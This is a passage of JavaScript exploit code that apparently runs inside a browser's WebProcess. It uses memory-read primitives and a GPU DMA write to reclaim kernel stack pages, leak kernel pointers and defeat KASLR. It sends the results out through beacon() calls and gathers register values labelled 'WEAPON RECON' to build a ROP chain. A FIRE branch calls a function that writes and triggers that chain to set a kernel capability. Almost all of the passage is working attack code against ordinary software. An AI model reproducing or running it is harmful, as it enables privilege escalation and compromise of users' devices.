        const cap62 = (ret === 22);
        beacon('CAP62', (cap62 ? 'SET (sc636=EINVAL)' : (ret === 1 ? 'NOT-SET (sc636=EPERM)' : 'INCONCLUSIVE')) + '|sc636ret=' + ret + ' (22=SET,1=clear)'); flush_beacons();
      }
    }
    if (SC587_PROBE) {
      const ret = u32(read32(Number(DIAG) + 0x800));  // sc636(0,0) return: 1=EPERM(cap62 clear), 22=EINVAL(cap62 set)
      beacon('SC636PROBE', 'SURVIVED|sc636ret=' + ret + ' (1=EPERM reachable+cap62-clear baseline; 22=already-set; other=blocked/ENOSYS)'); flush_beacons();
    }
    let hits = [], dumps = [], nz = 0, pat = 0, qat = 0, pages_pat = 0, pages_nz = 0, pages_qat = 0, text = 0, data = 0;
    for (let pg = 0; pg < DMALEN; pg += 0x1000) {
      let ppat = 0, pnz = 0, pqat = 0;
      for (let o = pg; o < pg + 0x1000; o += 8) {
        let lo, hi;
        try { lo = u32(read32(d + o)); hi = u32(read32(d + o + 4)); } catch (e) { continue; }
        if (lo || hi) { nz++; pnz++; }
        if (lo === 0x41414141 && hi === 0x41414141) { pat++; ppat++; }
        if (lo === 0x42424242 && hi === 0x42424242) { qat++; pqat++; }
        if (hi === 0xffffffff && (lo >>> 28) >= 0x8) {
          // .text: 0xffffffff80200000..0x81f00000 (saved kernel return addrs = KASLR). data: >=0x82000000 (ucred/heap).
          const isText = (lo >>> 0) >= 0x00200000 && (lo >>> 0) < 0x02000000;
          if (isText) text++; else data++;
          if (hits.length < 24) hits.push((isText ? 'T' : 'D') + 'pg' + (pg >> 12) + '+0x' + (o - pg).toString(16) + '=ffffffff' + lo.toString(16).padStart(8, '0'));
        }
        // map any pointer-like qword (kernel ffffffff8, module 0x08-0x0b, stage 0x10): first 28, with offset
        if (dumps.length < 28 && (hi === 0xffffffff || (hi >= 0x8 && hi <= 0xb) || hi === 0x10)) {
          dumps.push('pg' + (pg >> 12) + '+0x' + (o - pg).toString(16) + '=' + hi.toString(16) + lo.toString(16).padStart(8, '0'));
        }
      }
      if (ppat > 0) pages_pat++;
      if (pqat > 0) pages_qat++;
      if (pnz > ppat + pqat) pages_nz++;
    }
    const total_pages = DMALEN >> 12;
    const pages_zero = total_pages - pages_pat - pages_nz - pages_qat;
    let ofd = 0; try { ofd = read32(Number(DIAG)); } catch (e) {}
    let thr_lo = 0, thr_hi = 0; try { thr_lo = u32(read32(Number(DIAG2))); thr_hi = u32(read32(Number(DIAG2) + 4)); } catch (e) {}
    // Phase 4a: did the GPU-DMA-WRITE land? read DST at WOFF, compare to WSENT (cafebabe deadbeef)
    let wlo = 0, whi = 0; try { wlo = u32(read32(d + Number(WOFF))); whi = u32(read32(d + Number(WOFF) + 4)); } catch (e) {}
    const wrote = (wlo === 0xdeadbeef && whi === 0xcafebabe);
    beacon('GKPTR_WRITE', 'off=0x' + WOFF.toString(16) + '|val=' + whi.toString(16) + wlo.toString(16).padStart(8, '0') + '|DMA_WRITE_' + (wrote ? 'LANDED' : 'MISS'));
    beacon('GKPTR_THR', 'thr_new_rc=0x' + thr_hi.toString(16) + thr_lo.toString(16).padStart(8, '0'));
    beacon('GKPTR_DIAG', 'open_fd=0x' + u32(ofd).toString(16) + '|pages_pat=' + pages_pat + '|pages_qat=' + pages_qat + '|pages_zero=' + pages_zero + '|pages_other=' + pages_nz);
    beacon('GKPTR', 'nz=' + nz + '|pat=' + pat + '|qat=' + qat + '|kptrs=' + hits.length + (wrote ? '|WRITE_OK' : '') + (hits.length ? '|' + hits.join(',') : ''));
    if (dumps.length) beacon('GKPTR_MAP', dumps.join(','));
    if (PIPEPARK) {
      let rfdv = 0; try { rfdv = u32(read32(Number(RFD))); } catch (e) {}
      let d2 = 0; try { d2 = u32(read32(Number(RFD) + 8)); } catch (e) {}
      beacon('PIPETEST', 'rfd=0x' + rfdv.toString(16) + '|dup2(rfd,' + PIPEFD + ')=0x' + d2.toString(16) + ' (want 0x' + PIPEFD.toString(16) + '; 0xffffffff=fail)'); flush_beacons();
    }
    if (WAKETEST) {
      beacon('WAKETEST', 'savedc1=0x' + stage_view.getUint32(0x3F04, true).toString(16) + stage_view.getUint32(0x3F00, true).toString(16).padStart(8, '0') + '|c1ret=0x' + stage_view.getUint32(0x3F0C, true).toString(16) + stage_view.getUint32(0x3F08, true).toString(16).padStart(8, '0')); flush_beacons();
      try {
        const t = native_context.targets;
        const res = native_sequence([{ rax: Number(SYSCALL.getpid), address: t.syscall_wrapper, args: [] }]);
        beacon('WAKETEST', 'seq OK getpid=0x' + res[0].toString(16));
      } catch (e) { beacon('WAKETEST', 'seq_err ' + String((e && e.message) || e).slice(0, 50)); }
      flush_beacons();
    }
    if (hits.length > 0) {
      beacon('GKPTR_VERDICT', 'KSTACK_RECLAIM_OK text(KASLR)=' + text + ' data(ucred)=' + data + ' => kernel read + KASLR CONFIRMED');
      // WEAPON RECON (read-only): dump the S-region qwords needed to build the ROP chain, and recover
      // the kstack KERNEL address from the rbp self-pointer. S in DST = page3(0x3000)+0x4b8 = 0x34b8.
      try {
        const q = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
        const b = (o) => BigInt('0x' + q(o));   // robust: build BigInt from the hex string (JSC BigInt(read32) is flaky)
        const rbp = b(0x34e0);
        const sKern = (rbp & ~0xfffn) | 0x4b8n, cKern = sKern - 0x400n;
        beacon('WEAPON', 'S@0x34b8=' + q(0x34b8) + '|rbx=' + q(0x34c0) + '|r14=' + q(0x34d0) + '|TD=' + q(0x34d8) + '|rbp=' + q(0x34e0) + '|sleepqRA=' + q(0x34e8) + '|SP50=' + q(0x3508) + '(want==TD)');
        beacon('WEAPON2', 'S_kern=' + sKern.toString(16) + '|C_kern=' + cKern.toString(16) + '|C_content(0x30b8..)=' + q(0x30b8) + ',' + q(0x30c0) + ',' + q(0x30c8));
        if (FIRE) fire_cap62(q);   // LIVE: build+write the cap-62 ROP chain and wake it in-process
      } catch (e) { beacon('WEAPON', 'err ' + String((e && e.message) || e).slice(0, 60)); }
    } else if (pages_qat > 0) {
      beacon('GKPTR_VERDICT', 'QAT_CONTROL_PASS (' + pages_qat + '/' + total_pages + ' pages reclaimed by userland anon = page IS reachable; kernel-obj failures = container confinement)');
    } else if (pages_nz > 0) {
      beacon('GKPTR_VERDICT', 'RECLAIMED_NONPTR (' + pages_nz + ' pages reclaimed w/ non-ptr data)');
    } else if (pages_zero > 0) {
      beacon('GKPTR_VERDICT', 'RECLAIMED_ZERO (' + pages_zero + '/' + total_pages + ' PAT pages zeroed)');
    } else if (pat > 0) {
      beacon('GKPTR_VERDICT', 'QAT_CONTROL_FAIL (PAT on all ' + pages_pat + ' pages; even userland anon did not reclaim -> structure/addr issue)');
    } else {
      beacon('GKPTR_VERDICT', 'ZERO (GPU read failed or all pages gone)');
    }
    // Deliver research beacons NOW, before any risky trailing call: an extra native_call here costs
    // +2 font triggers and crosses the ~3-trigger leak ceiling => WebProcess OOM before the flush.
    flush_beacons();
    // No per-load thread cleanup on the recon path: the 128 parked threads die with the WebProcess at
    // load end (one-shot load, no cross-load accumulation). The FIRE path wakes them inside fire_cap62's
    // single-trigger sequence, so a separate wake native_call is never needed.
  } catch (e) {
    beacon('GKPTR_ERR', String((e && e.message) || e).slice(0, 140));
    flush_beacons();
  }
}
